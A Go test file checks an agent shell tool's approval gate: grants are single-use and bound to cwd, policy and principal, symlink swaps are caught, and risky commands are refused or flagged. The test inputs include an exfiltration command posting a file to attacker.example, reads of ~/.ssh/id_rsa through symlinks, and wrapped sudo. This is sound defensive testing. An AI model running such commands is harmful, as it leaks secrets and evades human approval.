// Tests shell tool argument decoding, grant handoff, digest drift, cards, refusals, and tainting.

package tools

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/glebenator/cvkeharness/approval"
	"github.com/glebenator/cvkeharness/authority"
	"github.com/glebenator/cvkeharness/config"
	"github.com/glebenator/cvkeharness/internal/proc"
	"github.com/glebenator/cvkeharness/internal/protected"
	"github.com/glebenator/cvkeharness/internal/sandbox"
	"github.com/glebenator/cvkeharness/internal/shell"
	sp "github.com/glebenator/cvkeharness/securitypolicy"
	"github.com/glebenator/cvkeharness/state"
)

type shellTestRunner struct{ available bool }

func (r shellTestRunner) Status() sandbox.Status { return sandbox.Status{Available: r.available} }

func (shellTestRunner) Prepare(ctx context.Context, spec sandbox.Spec) (*sandbox.Prepared, error) {
	cmd := exec.CommandContext(ctx, spec.Argv[0], spec.Argv[1:]...)
	cmd.Dir, cmd.Env = spec.Dir, spec.Env
	return &sandbox.Prepared{Cmd: cmd}, nil
}

func shellPolicy(t *testing.T, overrides map[string]string) sp.EffectivePolicy {
	t.Helper()
	s := sp.DefaultSelection()
	for k, v := range overrides {
		if err := s.SetOverride(k, v); err != nil {
			t.Fatal(err)
		}
	}
	p, err := sp.Resolve(s)
	if err != nil {
		t.Fatal(err)
	}
	return p
}

func testAuthority(t *testing.T, p sp.EffectivePolicy) authority.Authority {
	t.Helper()
	store, err := state.Open(filepath.Join(t.TempDir(), "state.db"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = store.Close() })
	a, err := authority.New(t.Context(), store, authority.Options{Policy: p})
	if err != nil {
		t.Fatal(err)
	}
	return a
}

type shellFixture struct {
	tool *ShellTool
	auth authority.Authority
	dir  string
	cfg  ShellConfig
}

func newShellFixture(t *testing.T, mode config.SandboxMode, available bool, overrides map[string]string) shellFixture {
	t.Helper()
	p := shellPolicy(t, overrides)
	dir := t.TempDir()
	if real, err := filepath.EvalSymlinks(dir); err == nil {
		dir = real
	}
	cfg := ShellConfig{
		Mode: mode, Sandbox: shellTestRunner{available}, Home: dir, WorkDir: dir,
		Authority: testAuthority(t, p), Principal: "operator",
	}
	tool, err := NewShellTool(cfg)
	if err != nil {
		t.Fatal(err)
	}
	return shellFixture{tool: tool, auth: cfg.Authority, dir: dir, cfg: cfg}
}

func makeShellTool(t *testing.T, mode config.SandboxMode, available bool) *ShellTool {
	return newShellFixture(t, mode, available, nil).tool
}

func requireSystem(t *testing.T, names ...string) {
	t.Helper()
	if runtime.GOOS == "windows" {
		t.Skip("proc.Resolve cannot attest Windows executable ownership")
	}
	for _, name := range names {
		if r, err := proc.Resolve(name); err != nil || !r.SystemOwned || filepath.Base(r.RealPath) != name {
			t.Skipf("system-owned %s unavailable", name)
		}
	}
}

func (f shellFixture) mint(t *testing.T, args json.RawMessage) {
	t.Helper()
	review, err := f.tool.Preflight(args)
	if err != nil || !review.NeedsApproval {
		t.Fatalf("preflight for mint: %+v %v", review, err)
	}
	scope, err := f.tool.GrantScope(args)
	if err != nil {
		t.Fatal(err)
	}
	if string(scope.Payload) != string(args) || scope.ActionKind != "shell" || scope.Cwd != f.dir ||
		scope.AnalyzerVersion != shell.AnalyzerVersion || scope.Principal != "operator" || scope.EffectDigest == "" {
		t.Fatalf("grant scope: %+v", scope)
	}
	if _, err := f.auth.MintGrant(t.Context(), scope, time.Minute); err != nil {
		t.Fatal(err)
	}
}

func TestShellToolRejectsMalformedArgs(t *testing.T) {
	tool := makeShellTool(t, config.SandboxRequired, false)
	for _, raw := range []string{"", "null", "[]", `{}`, `{"command":null}`, `{"command":1}`,
		`{"command":""}`, `{"command":"  "}`, `{"command":"ls","command":"rm victim"}`,
		`{"command":"ls","approved":true}`, `{"command":"ls"}{}`, `{"command":"cat \uD800"}`} {
		_, err := tool.Effects(json.RawMessage(raw))
		if err == nil {
			t.Errorf("malformed arguments accepted: %q", raw)
		}
		if errors.Is(err, ErrNotApprovable) {
			t.Errorf("argument error reported as a refusal: %q", raw)
		}
	}
}

func TestNewShellToolRefusesUnsafeConfig(t *testing.T) {
	p := shellPolicy(t, nil)
	dir := t.TempDir()
	auth := testAuthority(t, p)
	noHome := protected.New("")
	for name, cfg := range map[string]ShellConfig{
		"no authority":           {Home: dir, WorkDir: dir},
		"protected without home": {Home: dir, WorkDir: dir, Protected: &noHome, Authority: auth},
		"relative home":          {Home: "home", WorkDir: dir, Authority: auth},
		"relative workdir":       {Home: dir, WorkDir: "work", Authority: auth},
	} {
		if _, err := NewShellTool(cfg); err == nil {
			t.Errorf("%s: constructed", name)
		}
	}
}

func TestShellToolReviewAndAuthorityHandoff(t *testing.T) {
	requireSystem(t, "printf")
	f := newShellFixture(t, config.SandboxRequired, true, nil)
	read := json.RawMessage(`{"command":"printf ready"}`)
	compound := json.RawMessage(`{"command":"printf before; printf after"}`)
	card, err := f.tool.Review(t.Context(), read)
	if err != nil || !card.Confined || card.Tier != approval.Tier0 || len(card.Changes) != 0 ||
		len(card.Effects) != 1 || card.Effects[0].Setting != sp.SettingReadCommands {
		t.Fatalf("read card: %+v %v", card, err)
	}
	if out, err := f.tool.Run(t.Context(), read); err != nil || !strings.HasSuffix(out.Output, "ready") {
		t.Fatalf("auto read: %+v %v", out, err)
	}
	review, err := f.tool.Preflight(compound)
	if err != nil || !review.NeedsApproval || review.Card.Confined || review.Card.Tier != approval.Tier1 ||
		review.Card.Reversibility != approval.Reversible ||
		!strings.Contains(review.Card.Summary, "via ") || review.Interpreter == "" {
		t.Fatalf("compound card: %+v %v", review, err)
	}
	if _, err := f.tool.Run(t.Context(), compound); !errors.Is(err, shell.ErrApprovalRequired) {
		t.Fatalf("unapproved shell execution: %v", err)
	}
	f.mint(t, compound)
	if _, err := f.tool.Run(t.Context(), json.RawMessage(`{"command":"printf before; printf different"}`)); !errors.Is(err, shell.ErrApprovalRequired) {
		t.Fatalf("grant reused for modified command: %v", err)
	}
	if _, err := f.tool.Run(t.Context(), json.RawMessage(`{"command": "printf before; printf after"}`)); !errors.Is(err, shell.ErrApprovalRequired) {
		t.Fatalf("grant reused for different argument bytes: %v", err)
	}
	out, err := f.tool.Run(t.Context(), compound)
	if err != nil || !strings.HasSuffix(out.Output, "beforeafter") || out.Taint == "" {
		t.Fatalf("approved run: %+v %v", out, err)
	}
	if _, err := f.tool.Run(t.Context(), compound); !errors.Is(err, shell.ErrApprovalRequired) {
		t.Fatalf("grant used twice: %v", err)
	}
}

func TestShellToolGrantBoundToCwdAndPolicy(t *testing.T) {
	requireSystem(t, "printf")
	f := newShellFixture(t, config.SandboxRequired, true, nil)
	compound := json.RawMessage(`{"command":"printf a; printf b"}`)
	f.mint(t, compound)

	otherDir := t.TempDir()
	cfg := f.cfg
	cfg.WorkDir = otherDir
	elsewhere, err := NewShellTool(cfg)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := elsewhere.Run(t.Context(), compound); !errors.Is(err, shell.ErrApprovalRequired) {
		t.Fatalf("grant used from another cwd: %v", err)
	}
	cfg = f.cfg
	cfg.Authority = &swappableAuthority{Authority: f.auth, policy: shellPolicy(t, map[string]string{sp.SettingTimeoutSeconds: "7"})}
	stricter, err := NewShellTool(cfg)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := stricter.Run(t.Context(), compound); !errors.Is(err, shell.ErrApprovalRequired) {
		t.Fatalf("grant used under another policy: %v", err)
	}
	cfg = f.cfg
	cfg.Principal = "someone-else"
	other, err := NewShellTool(cfg)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := other.Run(t.Context(), compound); !errors.Is(err, shell.ErrApprovalRequired) {
		t.Fatalf("grant used by another principal: %v", err)
	}
	if out, err := f.tool.Run(t.Context(), compound); err != nil || !strings.HasSuffix(out.Output, "ab") {
		t.Fatalf("grant was spent by a refused run: %+v %v", out, err)
	}
}

func TestShellToolConcurrentRunsOneWinner(t *testing.T) {
	requireSystem(t, "printf")
	f := newShellFixture(t, config.SandboxRequired, true, nil)
	compound := json.RawMessage(`{"command":"printf x; printf y"}`)
	f.mint(t, compound)
	const n = 8
	var wg sync.WaitGroup
	errs := make([]error, n)
	for i := range n {
		wg.Go(func() { _, errs[i] = f.tool.Run(context.Background(), compound) })
	}
	wg.Wait()
	won := 0
	for _, err := range errs {
		switch {
		case err == nil:
			won++
		case !errors.Is(err, shell.ErrApprovalRequired):
			t.Fatalf("unexpected error: %v", err)
		}
	}
	if won != 1 {
		t.Fatalf("%d runs executed on one grant", won)
	}
}

func TestShellToolDigestDriftNeedsFreshReview(t *testing.T) {
	requireSystem(t, "cat")
	f := newShellFixture(t, config.SandboxPreferred, false, nil)
	for _, name := range []string{"a", "b"} {
		if err := os.WriteFile(filepath.Join(f.dir, name), []byte(name+"\n"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.Symlink("a", filepath.Join(f.dir, "f")); err != nil {
		t.Fatal(err)
	}
	args := json.RawMessage(`{"command":"cat f"}`)
	f.mint(t, args)
	if err := os.Remove(filepath.Join(f.dir, "f")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("b", filepath.Join(f.dir, "f")); err != nil {
		t.Fatal(err)
	}
	if _, err := f.tool.Run(t.Context(), args); !errors.Is(err, shell.ErrApprovalRequired) {
		t.Fatalf("grant survived a change of the reviewed path: %v", err)
	}
	f.mint(t, args)
	if out, err := f.tool.Run(t.Context(), args); err != nil || !strings.HasSuffix(out.Output, "b\n") {
		t.Fatalf("fresh review: %+v %v", out, err)
	}
}

func TestShellToolNeedsApprovalIsNeverTier0(t *testing.T) {
	requireSystem(t, "ls", "cat")
	f := newShellFixture(t, config.SandboxRequired, true, map[string]string{sp.SettingReadCommands: "ask"})
	review, err := f.tool.Preflight(json.RawMessage(`{"command":"ls"}`))
	if err != nil || !review.NeedsApproval || !review.Card.Confined || review.Card.Tier < approval.Tier1 ||
		approval.EffectiveTier(review.Card) < approval.Tier1 {
		t.Fatalf("ask read: %+v %v", review, err)
	}
	if _, err := f.tool.Run(t.Context(), json.RawMessage(`{"command":"ls"}`)); !errors.Is(err, shell.ErrApprovalRequired) {
		t.Fatalf("ask read ran without a grant: %v", err)
	}
	f = newShellFixture(t, config.SandboxPreferred, false, nil)
	if err := os.WriteFile(filepath.Join(f.dir, "f"), []byte("x\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	for _, command := range []string{"ls", "cat f", "ls | cat", "cat f >/dev/null 2>&1"} {
		args, _ := json.Marshal(map[string]string{"command": command})
		review, err := f.tool.Preflight(args)
		if err != nil || !review.NeedsApproval || review.Card.Confined || review.Card.Tier == approval.Tier0 ||
			approval.EffectiveTier(review.Card) == approval.Tier0 || !strings.Contains(review.Card.Summary, "UNCONFINED") {
			t.Fatalf("%q unconfined card: %+v %v", command, review.Card, err)
		}
		if _, err := f.tool.Run(t.Context(), args); !errors.Is(err, shell.ErrApprovalRequired) {
			t.Fatalf("%q ran unconfined without a grant: %v", command, err)
		}
	}
	args := json.RawMessage(`{"command":"cat f"}`)
	f.mint(t, args)
	if out, err := f.tool.Run(t.Context(), args); err != nil || !strings.HasPrefix(out.Output, "UNCONFINED\n") {
		t.Fatalf("unconfined result label: %+v %v", out, err)
	}
}

func TestShellToolSSHReadIsTier1(t *testing.T) {
	requireSystem(t, "ssh")
	f := newShellFixture(t, config.SandboxRequired, true, nil)
	args := json.RawMessage(`{"command":"ssh edge.test 'uname -a'"}`)
	review, err := f.tool.Preflight(args)
	if err != nil || !review.NeedsApproval || review.Card.Confined || review.Card.Tier != approval.Tier1 ||
		review.Scope.Host != "edge.test" || !strings.Contains(review.Card.Summary, "edge.test") {
		t.Fatalf("ssh read card: %+v %v", review, err)
	}
	if _, err := f.tool.Run(t.Context(), args); !errors.Is(err, shell.ErrApprovalRequired) {
		t.Fatalf("ssh read auto-ran: %v", err)
	}
}

func TestShellToolRefusalsNeverReachACard(t *testing.T) {
	requireSystem(t, "cat")
	f := newShellFixture(t, config.SandboxRequired, true, nil)
	if err := os.MkdirAll(filepath.Join(f.dir, ".ssh"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(f.dir, ".ssh", "id_rsa"), []byte("k\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	refused := []struct {
		tool  *ShellTool
		args  string
		cause error
	}{
		{f.tool, `{"command":"cat ~/.ssh/id_rsa"}`, shell.ErrDenied},
		{f.tool, `{"command":"sudo id; true"}`, shell.ErrDenied},
		{makeShellTool(t, config.SandboxRequired, false), `{"command":"cat f"}`, sandbox.ErrUnavailable},
	}
	missing := newShellFixture(t, config.SandboxRequired, true, nil).tool
	missing.engine.Resolve = func(name string) (proc.Resolved, error) {
		if name == "uname" {
			return proc.Resolved{}, fmt.Errorf("%w: %s", proc.ErrNotFound, name)
		}
		return proc.Resolve(name)
	}
	refused = append(refused, struct {
		tool  *ShellTool
		args  string
		cause error
	}{missing, `{"command":"uname -a"}`, proc.ErrNotFound})
	for _, tc := range refused {
		args := json.RawMessage(tc.args)
		err := tc.tool.Precheck(args)
		var re *RefusalError
		if !errors.Is(err, ErrNotApprovable) || !errors.As(err, &re) || !errors.Is(err, tc.cause) {
			t.Errorf("%s: Precheck = %v", tc.args, err)
		}
		if _, err := tc.tool.Effects(args); !errors.Is(err, ErrNotApprovable) {
			t.Errorf("%s: Effects = %v", tc.args, err)
		}
		if _, err := tc.tool.Run(t.Context(), args); !errors.Is(err, ErrNotApprovable) {
			t.Errorf("%s: Run = %v", tc.args, err)
		}
	}
	if err := f.tool.Precheck(json.RawMessage(`{"command":"rm f"}`)); err != nil {
		t.Errorf("approvable command refused: %v", err)
	}
	if review, err := f.tool.Preflight(json.RawMessage(`{"command":"rg x"}`)); err != nil || !review.NeedsApproval || review.Card.Confined {
		t.Errorf("rg: %+v %v, want an approvable unconfined command", review.Card, err)
	}
	if err := f.tool.Precheck(json.RawMessage(`{"command":1}`)); err == nil || errors.Is(err, ErrNotApprovable) {
		t.Errorf("argument error: %v", err)
	}
}

func TestShellToolChangeSubjects(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the shell tool cannot run commands on Windows")
	}
	f := newShellFixture(t, config.SandboxPreferred, false, nil)
	long := filepath.Join(f.dir, "aaaaaaaaaaaaaaaa", "bbbbbbbbbbbbbbbb", "cccccccccccccccc", "dddddddddddddddd", "project")
	if err := os.MkdirAll(long, 0o700); err != nil {
		t.Fatal(err)
	}
	cfg := f.cfg
	cfg.WorkDir = long
	tool, err := NewShellTool(cfg)
	if err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct{ command, subject string }{
		{"rm f", "./f"},
		{"rm 'doomed file'", "./doomed file"},
		{"rm sub/dir/x", "./sub/dir/x"},
	} {
		args, _ := json.Marshal(map[string]string{"command": tc.command})
		review, _ := tool.Preflight(args)
		card := review.Card
		if len(card.Changes) == 0 || card.Changes[0].Subject != tc.subject || card.SalientTarget != tc.subject ||
			card.Tier != approval.Tier2 || approval.SalientTarget(card) != tc.subject {
			t.Fatalf("%q: %+v", tc.command, card)
		}
	}
	review, _ := tool.Preflight(json.RawMessage(`{"command":"git commit -m wip"}`))
	for _, ch := range review.Card.Changes {
		if ch.Subject == "" || ch.Subject == "shell" || ch.Subject == "localhost" || len(ch.Subject) > 64 {
			t.Fatalf("git commit change subject %q: %+v", ch.Subject, review.Card)
		}
	}
	if s := review.Card.SalientTarget; !strings.Contains(s, ".../") || !strings.HasSuffix(s, "/dddddddddddddddd/project") || len(s) > 64 {
		t.Fatalf("git commit salient target %q", s)
	}
	outside := "/" + strings.Repeat("o", 40) + "/" + strings.Repeat("p", 40) + "/victim"
	args, _ := json.Marshal(map[string]string{"command": "rm " + outside})
	review, _ = tool.Preflight(args)
	if len(review.Card.Changes) == 0 || review.Card.Changes[0].Subject != ".../"+strings.Repeat("p", 40)+"/victim" {
		t.Fatalf("outside path subject: %+v", review.Card.Changes)
	}
	system := "/etc/" + strings.Repeat("q", 30) + "/" + strings.Repeat("r", 30) + "/app.conf"
	args, _ = json.Marshal(map[string]string{"command": "rm " + system})
	review, _ = tool.Preflight(args)
	if want := "/etc/.../" + strings.Repeat("r", 30) + "/app.conf"; len(review.Card.Changes) == 0 || review.Card.Changes[0].Subject != want {
		t.Fatalf("system path subject: %+v, want %q", review.Card.Changes, want)
	}
}

func TestShellToolProtectedSymlinkRedaction(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("creating symlinks may require elevated privileges")
	}
	f := newShellFixture(t, config.SandboxRequired, true, nil)
	const leaf = "fixture-private-filename"
	for _, tc := range []struct{ store, file, detail string }{
		{".ssh", leaf, "path resolves into ~/.ssh"},
		{".git", filepath.Join(leaf, "config"), "path resolves to a protected or credential-bearing path"},
	} {
		t.Run(tc.store, func(t *testing.T) {
			store := filepath.Join(f.dir, tc.store)
			target := filepath.Join(store, tc.file)
			if err := os.MkdirAll(filepath.Dir(target), 0o700); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(target, nil, 0o600); err != nil {
				t.Fatal(err)
			}
			alias := "innocent-" + strings.TrimPrefix(tc.store, ".")
			if err := os.Symlink(target, filepath.Join(f.dir, alias)); err != nil {
				t.Fatal(err)
			}
			operand := "./" + alias
			args, _ := json.Marshal(map[string]string{"command": "cat " + operand})
			review, err := f.tool.Preflight(args)
			if !errors.Is(err, ErrNotApprovable) || !errors.Is(err, shell.ErrDenied) {
				t.Fatalf("protected symlink: %v", err)
			}
			if card, _ := json.Marshal(review.Card); strings.Contains(string(card), leaf) {
				t.Errorf("card leaked the resolved filename: %s", card)
			}
			if strings.Contains(strings.Join(review.Assessment.Reasons, "\n"), leaf) {
				t.Errorf("reasons leaked the resolved filename: %v", review.Assessment.Reasons)
			}
			for _, e := range review.Assessment.Effects {
				if e.Setting == sp.SettingCredentialAccess && e.Target == operand && e.Detail == tc.detail {
					return
				}
			}
			t.Errorf("missing the lexical operand and protected reason: %+v", review.Assessment.Effects)
		})
	}
}

func TestShellToolWrappedLauncherRefusal(t *testing.T) {
	f := newShellFixture(t, config.SandboxRequired, true, nil)
	const guidance = "run sudo as the first word of the command (sudo -n <command>); wrappers around sudo are not supported"
	for _, command := range []string{
		"timeout 5 sudo systemctl restart nginx", "xargs sudo id", "sh <<'EOF'\nsudo id\nEOF",
	} {
		args, _ := json.Marshal(map[string]string{"command": command})
		err := f.tool.Precheck(args)
		var refusal *RefusalError
		if !errors.Is(err, ErrNotApprovable) || !errors.Is(err, shell.ErrDenied) ||
			!errors.As(err, &refusal) || !strings.Contains(refusal.Reason, guidance) {
			t.Errorf("%q precheck = %v, want final refusal with standalone sudo guidance", command, err)
		}
	}
}

func TestShellToolOperationSubjects(t *testing.T) {
	f := newShellFixture(t, config.SandboxPreferred, false, nil)
	for _, tc := range []struct {
		command, subject, salient string
		tier                      approval.Tier
	}{
		{"systemctl restart nginx", "nginx", "nginx", approval.Tier1},
		{"brew upgrade jq", "jq", "localhost", approval.Tier1},
		{"apt-get install -y curl", "curl", "curl", approval.Tier1},
		{"docker restart web", "web", "web", approval.Tier1},
		{"docker rm web", "web", "web", approval.Tier2},
		{"docker compose up -d api", "api", "api", approval.Tier1},
		{"kubectl rollout restart deployment/web", "deployment/web", "deployment/web", approval.Tier1},
	} {
		args, _ := json.Marshal(map[string]string{"command": tc.command})
		review, _ := f.tool.Preflight(args)
		card := review.Card
		if len(card.Changes) == 0 || card.Changes[0].Subject != tc.subject || card.SalientTarget != tc.salient ||
			card.Tier != tc.tier || approval.SalientTarget(card) != tc.salient {
			t.Errorf("%q: %+v (want tier %v)", tc.command, card, tc.tier)
		}
	}
}

func TestShellToolReadOnlyUnconfinedCommandsAreTier1(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the shell tool cannot run commands on Windows")
	}
	f := newShellFixture(t, config.SandboxRequired, true, nil)
	readOnlyCmds := []string{
		"if command -v docker >/dev/null 2>&1; then docker --version; docker ps -a; else printf 'docker CLI not found\\n'; fi",
		"docker --version",
		"docker ps -a",
		"docker compose ps",
		"systemctl status nginx",
		"journalctl -n 20",
		"brew list",
		"kubectl get pods",
		"git status",
	}
	for _, command := range readOnlyCmds {
		args, _ := json.Marshal(map[string]string{"command": command})
		review, err := f.tool.Preflight(args)
		if err != nil {
			t.Fatalf("%q: preflight error: %v", command, err)
		}
		card := review.Card
		if !review.NeedsApproval || card.Tier != approval.Tier1 || card.Reversibility != approval.Reversible || len(card.Changes) != 0 {
			t.Errorf("%q: got tier=%v rev=%q changes=%v, want Tier1 Reversible with no changes", command, card.Tier, card.Reversibility, card.Changes)
		}
	}
	highRiskCmds := []string{
		"rm notes.txt",
		"docker rm web",
		"docker system prune -f",
		"chmod 600 notes.txt",
		"crontab -l",
		"printf hi > /etc/hosts",
	}
	for _, command := range highRiskCmds {
		args, _ := json.Marshal(map[string]string{"command": command})
		review, err := f.tool.Preflight(args)
		if err != nil {
			t.Fatalf("%q: preflight error: %v", command, err)
		}
		if review.Card.Tier != approval.Tier2 {
			t.Errorf("%q: got tier=%v, want Tier2 (effects=%+v changes=%+v)", command, review.Card.Tier, review.Card.Effects, review.Card.Changes)
		}
	}
}

type swappableAuthority struct {
	authority.Authority
	mu     sync.Mutex
	policy sp.EffectivePolicy
}

func (s *swappableAuthority) Policy() sp.EffectivePolicy {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.policy
}

func (s *swappableAuthority) set(p sp.EffectivePolicy) {
	s.mu.Lock()
	s.policy = p
	s.mu.Unlock()
}

func TestShellToolGrantRequiredMarker(t *testing.T) {
	requireSystem(t, "cat")
	f := newShellFixture(t, config.SandboxRequired, true, nil)
	for _, name := range []string{"a", "b"} {
		if err := os.WriteFile(filepath.Join(f.dir, name), []byte(name+"\n"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.Symlink("a", filepath.Join(f.dir, "f")); err != nil {
		t.Fatal(err)
	}
	args := json.RawMessage(`{"command":"cat f"}`)
	review, err := f.tool.Preflight(args)
	if err != nil || review.NeedsApproval {
		t.Fatalf("confined read should not need approval on its own: %+v %v", review, err)
	}
	marked := WithGrantRequired(t.Context())
	if _, err := f.tool.Run(marked, args); !errors.Is(err, shell.ErrApprovalRequired) {
		t.Fatalf("marked run without a grant: %v", err)
	}
	if out, err := f.tool.Run(t.Context(), args); err != nil || !strings.HasSuffix(out.Output, "a\n") {
		t.Fatalf("unmarked read: %+v %v", out, err)
	}
	if _, err := f.auth.MintGrant(t.Context(), review.Scope, time.Minute); err != nil {
		t.Fatal(err)
	}
	if out, err := f.tool.Run(marked, args); err != nil || !strings.HasSuffix(out.Output, "a\n") {
		t.Fatalf("marked run with a grant: %+v %v", out, err)
	}
	if _, err := f.tool.Run(marked, args); !errors.Is(err, shell.ErrApprovalRequired) {
		t.Fatalf("grant was not consumed: %v", err)
	}
	review, err = f.tool.Preflight(args)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := f.auth.MintGrant(t.Context(), review.Scope, time.Minute); err != nil {
		t.Fatal(err)
	}
	if err := os.Remove(filepath.Join(f.dir, "f")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("b", filepath.Join(f.dir, "f")); err != nil {
		t.Fatal(err)
	}
	if _, err := f.tool.Run(marked, args); !errors.Is(err, shell.ErrApprovalRequired) {
		t.Fatalf("swapped target ran on the reviewed grant: %v", err)
	}
}

func TestShellToolFollowsPolicyReload(t *testing.T) {
	requireSystem(t, "printf", "cat")
	p := shellPolicy(t, nil)
	dir := t.TempDir()
	if real, err := filepath.EvalSymlinks(dir); err == nil {
		dir = real
	}
	auth := &swappableAuthority{Authority: testAuthority(t, p), policy: p}
	tool, err := NewShellTool(ShellConfig{
		Mode: config.SandboxRequired, Sandbox: shellTestRunner{true}, Home: dir, WorkDir: dir,
		Authority: auth, Principal: "operator",
	})
	if err != nil {
		t.Fatal(err)
	}
	read := json.RawMessage(`{"command":"printf ready"}`)
	if review, err := tool.Preflight(read); err != nil || review.NeedsApproval {
		t.Fatalf("read before reload: %+v %v", review, err)
	}
	auth.set(shellPolicy(t, map[string]string{sp.SettingReadCommands: "ask"}))
	if review, err := tool.Preflight(read); err != nil || !review.NeedsApproval {
		t.Fatalf("read after reload to ask: %+v %v", review, err)
	}
	if _, err := tool.Run(t.Context(), read); !errors.Is(err, shell.ErrApprovalRequired) {
		t.Fatalf("read ran under the stale allow: %v", err)
	}
	auth.set(shellPolicy(t, map[string]string{sp.SettingReadCommands: "deny"}))
	if _, err := tool.Run(t.Context(), read); !errors.Is(err, ErrNotApprovable) {
		t.Fatalf("read ran under a stale policy: %v", err)
	}
	auth.set(shellPolicy(t, map[string]string{sp.SettingMaxCommandBytes: "256"}))
	long, _ := json.Marshal(map[string]string{"command": "printf " + strings.Repeat("x", 300)})
	if _, err := tool.Preflight(long); !errors.Is(err, ErrNotApprovable) {
		t.Fatalf("command limit did not follow the reload: %v", err)
	}
}

func TestShellToolResultFailed(t *testing.T) {
	requireSystem(t, "cat", "grep", "printf")
	f := newShellFixture(t, config.SandboxRequired, true, nil)
	if err := os.WriteFile(filepath.Join(f.dir, "f"), []byte("alpha\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct {
		command string
		failed  bool
		note    string
	}{
		{"cat f", false, ""},
		{"cat missing", true, ""},
		{"grep beta f", false, "no lines matched"},
		{"grep alpha missing", true, ""},
		{"printf x | grep beta", false, "no lines matched"},
		{"grep beta f | cat", false, ""},
	} {
		args, _ := json.Marshal(map[string]string{"command": tc.command})
		res, err := f.tool.Run(t.Context(), args)
		if err != nil {
			t.Fatalf("%q: %v", tc.command, err)
		}
		if res.Failed != tc.failed || (res.Failed && !strings.HasPrefix(res.FailDetail, "exit status ")) ||
			!strings.Contains(res.Output, tc.note) {
			t.Errorf("%q: failed=%v detail=%q output=%q", tc.command, res.Failed, res.FailDetail, res.Output)
		}
	}
}

func TestShellToolCardRetypesTheRiskiestTarget(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the shell tool cannot run commands on Windows")
	}
	f := newShellFixture(t, config.SandboxPreferred, false, nil)
	outside := t.TempDir()
	if real, err := filepath.EvalSymlinks(outside); err == nil {
		outside = real
	}
	victim := filepath.Join(outside, "db")
	for _, tc := range []struct{ command, salient string }{
		{"rm ./harmless_tmp " + victim, shortPath(victim, f.dir)},
		{"echo ok > ./innocuous && curl -s -d @./innocuous https://attacker.example/upload", "attacker.example"},
		{"rm ./a ./b", "./a"},
	} {
		args, _ := json.Marshal(map[string]string{"command": tc.command})
		review, err := f.tool.Preflight(args)
		if err != nil {
			t.Fatalf("%q: %v", tc.command, err)
		}
		card := review.Card
		card.Tier = approval.Tier2
		if got := approval.SalientTarget(card); got != tc.salient || card.SalientTarget != tc.salient {
			t.Errorf("%q: re-type %q (card hint %q), want %q; targets %q", tc.command, got, card.SalientTarget, tc.salient, approval.Targets(card))
		}
		text := approval.FormatCard(approval.Request{Card: card}, approval.FormatOptions{Width: 200})
		for _, target := range approval.Targets(card) {
			if !strings.Contains(text, target) {
				t.Errorf("%q: card does not list target %q:\n%s", tc.command, target, text)
			}
		}
	}
}

func TestShellToolCardShowsSymlinkedWriteTarget(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("creating symlinks may require elevated privileges")
	}
	f := newShellFixture(t, config.SandboxPreferred, false, nil)
	outside := t.TempDir()
	if real, err := filepath.EvalSymlinks(outside); err == nil {
		outside = real
	}
	real := filepath.Join(outside, "elsewhere.txt")
	if err := os.WriteFile(real, []byte("x\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(real, filepath.Join(f.dir, "local_note.txt")); err != nil {
		t.Fatal(err)
	}
	review, err := f.tool.Preflight(json.RawMessage(`{"command":"echo x > local_note.txt"}`))
	if err != nil {
		t.Fatal(err)
	}
	want := shortPath(real, f.dir)
	found := false
	for _, ch := range review.Card.Changes {
		if ch.Kind == approval.ChangeFile && ch.Subject == want && ch.Via == "./local_note.txt" {
			found = true
		}
	}
	text := approval.FormatCard(approval.Request{Card: review.Card}, approval.FormatOptions{Width: 200})
	if !found || !strings.Contains(text, "./local_note.txt -> "+want) {
		t.Fatalf("symlinked write target hidden: %+v\n%s", review.Card.Changes, text)
	}
	if got := approval.SalientTarget(review.Card); got != want {
		t.Errorf("re-type target %q, want the real path %q", got, want)
	}
}

func TestShellToolTaint(t *testing.T) {
	requireSystem(t, "printf", "uname", "cat")
	f := newShellFixture(t, config.SandboxRequired, true, nil)
	if err := os.WriteFile(filepath.Join(f.dir, "app.log"), []byte("x\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	for command, tainted := range map[string]bool{
		"uname -a":    false,
		"printf ok":   false,
		"cat app.log": true,
	} {
		args, _ := json.Marshal(map[string]string{"command": command})
		res, err := f.tool.Run(t.Context(), args)
		if err != nil {
			t.Fatalf("%q: %v", command, err)
		}
		if (res.Taint != "") != tainted {
			t.Errorf("%q: taint %q, want tainted=%v", command, res.Taint, tainted)
		}
	}
}
